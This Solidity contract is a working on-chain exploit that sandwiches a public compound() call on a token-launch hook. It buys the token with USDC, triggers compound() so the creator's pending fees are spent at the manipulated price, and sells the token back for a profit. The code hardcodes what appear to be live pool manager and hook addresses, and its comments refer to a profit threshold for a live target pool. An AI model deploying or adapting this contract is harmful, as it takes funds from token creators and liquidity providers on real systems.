// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IPoolManagerMin {
    struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
    struct SwapParams { bool zeroForOne; int256 amountSpecified; uint160 sqrtPriceLimitX96; }
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PoolKey memory key, SwapParams memory params, bytes calldata hookData) external returns (int256 delta);
    function sync(address currency) external;
    function settle() external payable returns (uint256);
    function take(address currency, address to, uint256 amount) external;
}

interface ILaunchHookMin {
    struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
    function compound(PoolKey calldata key, uint256 liquidityDelta, uint256 burnTokenAmount, uint256 maxQuote) external;
}

/// @notice EX-64 LIFT V2 permissionless LaunchHook.compound sandwich.
/// Single atomic transaction: buy token with USDC, call public compound() to
/// spend creator pending fees at the manipulated spot, sell token back to USDC.
/// NEVER deploy/broadcast without reviewing the NO-GO report; the live BIRDIE
/// pending pool yields only ~1.27 USDC gross (below the campaign $5 threshold).
contract LiftSandwich {
    IPoolManagerMin public constant PM = IPoolManagerMin(0x8366a39CC670B4001A1121B8F6A443A643e40951);
    address public constant USDC = 0x3600000000000000000000000000000000000000;
    address public constant HOOK = 0xca55CDde6578F6f8113dd339520E13418Abc2acC;
    uint160 public constant MIN_SQRT = 4295128740;
    uint160 public constant MAX_SQRT = 1461446703485210103287273052203988822378723970341;

    address public owner;

    constructor() {
        owner = msg.sender;
    }

    /// @notice Core atomic sandwich. Contract must already hold `frontQuoteIn` USDC.
    function attack(address token, uint256 frontQuoteIn, uint256 liquidityDelta, uint256 burnTokenAmount, uint256 maxQuote)
        public
        returns (int256 profit, uint256 gasUsed)
    {
        uint256 g0 = gasleft();
        uint256 u0 = IERC20Min(USDC).balanceOf(address(this));
        PM.unlock(abi.encode(token, true, -int256(frontQuoteIn)));
        uint256 tokenBal = IERC20Min(token).balanceOf(address(this));
        ILaunchHookMin(HOOK).compound(
            ILaunchHookMin.PoolKey(USDC, token, 0, 200, HOOK),
            liquidityDelta,
            burnTokenAmount,
            maxQuote
        );
        PM.unlock(abi.encode(token, false, -int256(tokenBal)));
        profit = int256(IERC20Min(USDC).balanceOf(address(this))) - int256(u0);
        gasUsed = g0 - gasleft();
    }

    /// @notice Pull front-leg USDC from caller, execute atomic sandwich, return all USDC + dust to caller.
    function attackWithFunding(
        address token,
        uint256 frontQuoteIn,
        uint256 liquidityDelta,
        uint256 burnTokenAmount,
        uint256 maxQuote
    ) external returns (int256 profit, uint256 gasUsed) {
        require(IERC20Min(USDC).transferFrom(msg.sender, address(this), frontQuoteIn), "funding");
        uint256 u0 = IERC20Min(USDC).balanceOf(address(this));
        (int256 p, uint256 g) = attack(token, frontQuoteIn, liquidityDelta, burnTokenAmount, maxQuote);
        uint256 u1 = IERC20Min(USDC).balanceOf(address(this));
        uint256 tokenBal = IERC20Min(token).balanceOf(address(this));
        if (u1 > 0) require(IERC20Min(USDC).transfer(msg.sender, u1), "usdc return");
        if (tokenBal > 0) require(IERC20Min(token).transfer(msg.sender, tokenBal), "token return");
        profit = int256(u1) - int256(u0);
        gasUsed = g;
        p;
    }

    /// @notice Sweep any balances back to owner (recovery path if a call reverts).
    function sweep(address token) external {
        require(msg.sender == owner, "owner");
        uint256 ub = IERC20Min(USDC).balanceOf(address(this));
        if (ub > 0) IERC20Min(USDC).transfer(owner, ub);
        if (token != address(0) && token != USDC) {
            uint256 tb = IERC20Min(token).balanceOf(address(this));
            if (tb > 0) IERC20Min(token).transfer(owner, tb);
        }
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(PM), "not pm");
        (address token, bool zeroForOne, int256 amountSpecified) = abi.decode(data, (address, bool, int256));
        IPoolManagerMin.PoolKey memory key = IPoolManagerMin.PoolKey(USDC, token, 0, 200, HOOK);
        IPoolManagerMin.SwapParams memory p = IPoolManagerMin.SwapParams(
            zeroForOne,
            amountSpecified,
            zeroForOne ? MIN_SQRT : MAX_SQRT
        );
        int256 d = PM.swap(key, p, "");
        int128 a0 = int128(d >> 128);
        int128 a1 = int128(d);
        _settleOrTake(USDC, a0);
        _settleOrTake(token, a1);
        return abi.encode(d);
    }

    function _settleOrTake(address c, int128 a) internal {
        if (a < 0) {
            uint256 amt = uint256(int256(-a));
            PM.sync(c);
            require(IERC20Min(c).transfer(address(PM), amt), "transfer");
            PM.settle();
        } else if (a > 0) {
            PM.take(c, address(this), uint256(int256(a)));
        }
    }
}
